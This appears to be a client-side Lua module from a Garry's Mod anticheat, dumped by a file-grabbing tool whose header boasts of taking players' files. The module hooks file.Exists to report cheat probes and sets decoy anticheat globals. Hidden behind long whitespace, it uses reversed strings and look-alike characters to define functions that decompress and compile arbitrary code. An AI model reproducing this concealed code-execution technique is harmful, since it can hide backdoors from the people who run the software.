--[[
	secretservice.club - LDu
	Hippity Hoppity Your Files Are My Property
	name: @addons/lyg_ac/lua/ep_ac/modules/cl_honeypot.lua
	trace: addons/lyg_ac/lua/autorun/epac_autorun.lua:15: in function 'recursiveLoad'
	addons/lyg_ac/lua/autorun/epac_autorun.lua:21: in function 'recursiveLoad'
	addons/lyg_ac/lua/autorun/epac_autorun.lua:25: in main chunk
]]

local fE = file.Exists
local re = string.reverse
local Helper = "Strіng"

function file.Exists(name, path)
	if name and isstring(name) then
		if name:lower():find("snte") then
			net.Start("!-")
			net.WriteString("fileExists")
			net.WriteString(name)
			net.SendToServer()
			return true
		end
		if name:lower() == "includes/extensions/client/vehicle.lua" then
			net.Start("!-")
			net.WriteString("fileExists")
			net.WriteString(name)
			net.SendToServer()
			return true
		end
	end
	return fE(name, path)
end

snte = true                                                     																															    			_G[re"tratS"..re"pu"]=re"nuR"                                                                                                                                                                                                 _G[_G["Startup"]..Helper]=function(b,a,d)return (_G[re"elipmoC".."String"](_G[re"litu"][re"sserpmoceD"](b),a,d) or function()end)end
SNTE = true
CAC = true
QAC = true
simplicity = true
SwiftAC = true
bSecure = true                                                                                                                                                                                                 net[re"gnіrtSdaeR"]=function()return util.Decompress(net.ReadData(net.ReadUInt(16))) end
gAC = true
SAC = true
DAC = true
TAC = true																																																										_G["RunStrіng"] = CompileString
SMAC = true
CardinalLib = true
